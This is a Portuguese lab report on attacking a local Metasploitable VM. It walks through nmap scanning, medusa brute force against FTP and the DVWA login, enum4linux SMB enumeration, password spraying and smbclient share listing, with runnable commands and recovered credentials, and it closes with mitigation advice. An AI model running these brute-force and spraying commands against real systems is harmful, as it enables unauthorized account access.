# Relatório de Teste — Ataque de Força Bruta e Enumeração SMB

## 1. Informações Gerais
- **Data:** 16/12/2026
- **Alvo:** `192.168.56.101` (Metasploitable)
- **Portas identificadas (abertas):** `21` (FTP), `22` (SSH), `80` (HTTP), `139` e `445` (SMB)
- **Ferramentas utilizadas:** Kali Linux, Metasploitable, `nmap`, `enum4linux`, `medusa`, `smbclient` e DVWA (*Damn Vulnerable Web Application*)

---

## 2. Wordlists Simples Utilizadas
- **Wordlist de usuários (`users.txt`):** 4 entradas (`user`, `msfadmin`, `admin`, `root`)
- **Wordlist de senhas (`pass.txt`):** 4 entradas (`123456`, `password`, `qwerty`, `msfadmin`)
- **Wordlist de usuários SMB (`smb_users.txt`):** 3 entradas (`user`, `msfadmin`, `service`)
- **Wordlist de Password Spraying (`senhas_spray.txt`):** 4 entradas (`password`, `123456`, `Welcome123`, `msfadmin`)
- **Critério de seleção:** Listas reduzidas para testes iniciais rápidos em ambiente de laboratório, evitando bloqueio imediato de contas.

---

## 3. Comandos Executados

### 3.1. Reconhecimento e Força Bruta em FTP
Verificação de conectividade, escaneamento de portas/serviços e criação das wordlists:

```bash
ping -c 3 192.168.56.101
nmap -sV -p 21,22,80,445,139 192.168.56.101
ftp 192.168.56.101

echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
```

Ataque de força bruta no serviço FTP com o Medusa:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

- **Resultado:** Foram realizadas 17 tentativas, com sucesso para a credencial **`msfadmin:msfadmin`**.

### 3.2. Força Bruta em Aplicação Web (DVWA)
Foi acessado o endereço `http://192.168.56.101/dvwa/login.php` e, pelo modo desenvolvedor do navegador (campo *Request*), verificou-se a estrutura da requisição com um login inválido (`hellen:123`), que retornou `Login failed`.

Ataque com o Medusa utilizando as mesmas wordlists (`users.txt` e `pass.txt`):

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m FAIL:'Login failed' -t 6
```

- **Resultado:** Na primeira execução (10 tentativas) não houve sucesso; ao repetir o comando (8 tentativas), a primeira combinação funcionou: **`admin:password`**, concedendo acesso completo ao painel do DVWA (Setup, SQL Injection, etc.).

### 3.3. Ataque em Cadeia: Enumeração SMB e Password Spraying
Simulação em cenário corporativo mal configurado para testar usuários existentes com senhas fracas, reduzindo o risco de bloqueio de conta.

**1. Enumeração SMB:**
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```
A enumeração retornou diversos usuários e RIDs do sistema.

**2. Criação das wordlists para Password Spraying:**
```bash
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
```

**3. Execução do ataque com Medusa (SMB):**
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
- **Resultado:** Em 12 tentativas, o Medusa retornou **`ACCOUNT FOUND`** para **`msfadmin:msfadmin`**.

**4. Validação do acesso aos compartilhamentos:**
```bash
smbclient -L //192.168.56.101 -U msfadmin
```
Com a senha `msfadmin`, foi possível listar os compartilhamentos da máquina alvo, confirmando o acesso indevido e o risco de leitura, envio de arquivos e navegação no sistema.

---

## 4. Validação de Acessos (Resumo em Terminal)

### 4.1. FTP (Porta 21)
```text
$ medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
Total: 17 tentativas
[+] [ftp] Host: 192.168.56.101 | User: msfadmin | Password: msfadmin | Status: VALID
```

### 4.2. HTTP / DVWA (Porta 80)
```text
$ medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m FAIL:'Login failed' -t 6
Execucao 1: 10 tentativas sem sucesso
Execucao 2: 8 tentativas
[+] [http] Host: 192.168.56.101 | User: admin | Password: password | Status: VALID
Impacto: Acesso ao painel do DVWA (Setup, SQL Injection, etc.)
```

### 4.3. Enumeração SMB e Password Spraying (Portas 139 / 445)
```text
$ enum4linux -a 192.168.56.101 | tee enum4_output.txt
Resultado: Usuarios e RIDs enumerados no alvo 192.168.56.101

$ medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
Total: 12 tentativas
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 | User: msfadmin | Password: msfadmin

$ smbclient -L //192.168.56.101 -U msfadmin
Resultado: Lista de compartilhamentos SMB exibida com sucesso
```

---

## 5. Recomendações de Mitigação
1. **Política de senhas fortes:** Eliminar senhas padrão ou fracas (`msfadmin`, `password`, `123456`, etc.) e exigir senhas longas e complexas.
2. **Bloqueio de conta e *rate limiting*:** Configurar bloqueio temporário, atraso progressivo ou limite de tentativas de login em FTP, HTTP e SMB para impedir força bruta e *password spraying*.
3. **Restrição de enumeração SMB:** Desabilitar sessões nulas/anônimas e limitar a exposição das portas `139` e `445` apenas à rede interna confiável por meio de firewall.
4. **Autenticação multifator (MFA) e atualização:** Habilitar MFA sempre que suportado e manter serviços/aplicações em versões seguras e isoladas fora da produção quando forem de laboratório.

---

## 6. Referências e Links do Laboratório
- **Repositório do projeto:** `https://github.com/HellenLatiffa/testes-enumeracao-smb`
- **Aplicação testada (ambiente local):** `http://192.168.56.101/dvwa/login.php`
- **Ferramenta Medusa:** `https://www.foofus.net/goons/medusa/`
